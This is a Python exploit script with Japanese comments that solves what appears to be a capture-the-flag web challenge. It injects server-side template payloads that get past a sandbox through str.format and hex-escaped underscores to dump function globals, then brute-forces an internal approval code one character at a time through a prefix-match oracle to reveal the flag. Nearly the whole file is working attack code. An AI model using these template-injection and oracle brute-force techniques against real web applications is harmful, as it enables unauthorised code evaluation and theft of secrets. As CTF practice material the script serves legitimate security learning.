#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
蜃楼海市 / 通知配信ポータル SSTI ソルバ
  Stage 1: SSTI(独自ミニエンジン)の str.format 迂回で任意の式を評価し、
           greet.__globals__ などを読み出す（偵察・再現用）。
  Stage 2: 内部承認API /internal/dispatch-6504f666 の「先頭一致文字数」
           オラクルで approval_code を1文字ずつ復元し、level=極秘 で Flag 開示。

標準ライブラリのみ。web-04.ctfd.contest に到達できるマシンで実行すること。

  python3 solver.py            # 全自動 (Stage1 で疎通確認 → Stage2 で Flag)
  python3 solver.py --dump     # greet.__globals__ を丸ごとダンプして終了
  python3 solver.py --eval '…' # 任意の差し込み式を1つ評価して表示
"""
import argparse
import re
import string
import sys
import urllib.error
import urllib.parse
import urllib.request

BASE_URL  = "http://web-04.ctfd.contest"
FORM_URL  = BASE_URL + "/"                               # SSTI 入口 (textarea name=template)
DISPATCH  = BASE_URL + "/internal/dispatch-6504f666"     # 内部承認API

CHARSET_BASE = string.digits + string.ascii_lowercase + string.ascii_uppercase + "-_"
CHARSET_EXT  = CHARSET_BASE + "!#$%&()*+,./:;<=>?@[]^{|}~"

MATCH_RE = re.compile(r'先頭\s*(\d+)\s*文字まで一致')
TIMEOUT  = 10


# ---------------------------------------------------------------------------
# HTTP ヘルパ
# ---------------------------------------------------------------------------
def _post(url, fields):
    data = urllib.parse.urlencode(fields).encode()
    req = urllib.request.Request(url, data=data, method="POST")
    try:
        with urllib.request.urlopen(req, timeout=TIMEOUT) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


# ---------------------------------------------------------------------------
# Stage 1: SSTI
# ---------------------------------------------------------------------------
def hexlify(s: str) -> str:
    """文字列を \\xNN 連結に（ブロックワード/__ フィルタ回避用）。"""
    return "".join("\\x%02x" % b for b in s.encode())


def ssti_format(field: str) -> str:
    """
    str.format の書式機械でサンドボックスを迂回し、format フィールド `field`
    （例: '0.__globals__[settings].__dict__'）を評価する式を組み立てる。
    __  は \\x5f\\x5f 等に落としてソース上のフィルタを回避する。
    """
    safe = field.replace("__", r"\x5f\x5f")
    return "{{'{%s}'.format(greet)}}" % safe


def ssti_eval(field: str) -> str:
    """差し込み式を POST し、プレビュー結果から評価値だけを抽出して返す。"""
    payload = ssti_format(field)
    _, body = _post(FORM_URL, {"template": payload})
    # テンプレ既定文の末尾に結果が差し込まれる。HTML をざっくり除去して返す。
    text = re.sub(r"<[^>]+>", "", body)
    text = text.replace("&lt;", "<").replace("&gt;", ">").replace("&amp;", "&")
    return text.strip()


def dump_globals():
    print("[*] greet.__globals__ をダンプ中 ...")
    out = ssti_eval("0.__globals__")
    print(out)


# ---------------------------------------------------------------------------
# Stage 2: 先頭一致オラクル総当たり
# ---------------------------------------------------------------------------
def oracle(code: str):
    """
    approval_code=code を投げ、(一致文字数 or None, status, body) を返す。
    None は「不一致メッセージが無い」= 承認成功(Flag)を意味する。
    """
    st, body = _post(DISPATCH, {"approval_code": code, "to": "x", "level": "極秘"})
    m = MATCH_RE.search(body)
    return (int(m.group(1)) if m else None), st, body


def recover_code():
    prefix = ""
    for _ in range(256):
        target = len(prefix) + 1
        found = None
        for charset in (CHARSET_BASE, CHARSET_EXT):
            for c in dict.fromkeys(charset):          # 重複除去しつつ順序維持
                n, _st, body = oracle(prefix + c)
                if n is None:                         # 完全一致 → Flag
                    print("[+] 承認成功:", repr(prefix + c))
                    return prefix + c, body
                if n >= target:                       # この文字で一致長が伸びた
                    found = c
                    break
            if found:
                break
        if found is None:
            # これ以上伸びない = prefix 自体が承認コード。そのまま送って確認。
            _n, _st, body = oracle(prefix)
            return prefix, body
        prefix += found
        print("[*] 確定:", prefix)
    raise SystemExit("[!] 打ち切り（charset 不足の可能性）prefix=" + prefix)


def extract_flag(body: str):
    m = re.search(r"(FLAG\{[^}]*\})", body)
    return m.group(1) if m else None


# ---------------------------------------------------------------------------
# main
# ---------------------------------------------------------------------------
def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--dump", action="store_true", help="greet.__globals__ をダンプして終了")
    ap.add_argument("--eval", metavar="FIELD",
                    help="任意の format フィールドを1つ評価 (例: 0.__globals__[settings].__dict__)")
    args = ap.parse_args()

    if args.eval:
        print(ssti_eval(args.eval))
        return
    if args.dump:
        dump_globals()
        return

    # 全自動
    print("[*] Stage1: SSTI 疎通確認 ...")
    probe = ssti_eval("0.__class__")           # → <class 'function'>
    if "function" not in probe:
        print("[!] SSTI の str.format 迂回に失敗。レスポンス:")
        print(probe)
        sys.exit(1)
    print("[+] str.format 迂回 OK (greet は", probe.splitlines()[-1].strip(), ")")

    print("[*] Stage2: 承認コードを先頭一致オラクルで復元 ...")
    code, body = recover_code()
    print("[+] approval_code =", code)
    print("-" * 60)
    print(body.strip())
    print("-" * 60)
    flag = extract_flag(body)
    if flag:
        print("[+] FLAG:", flag)
    else:
        print("[!] 本文から FLAG を自動抽出できず。上の本文を確認。")


if __name__ == "__main__":
    main()
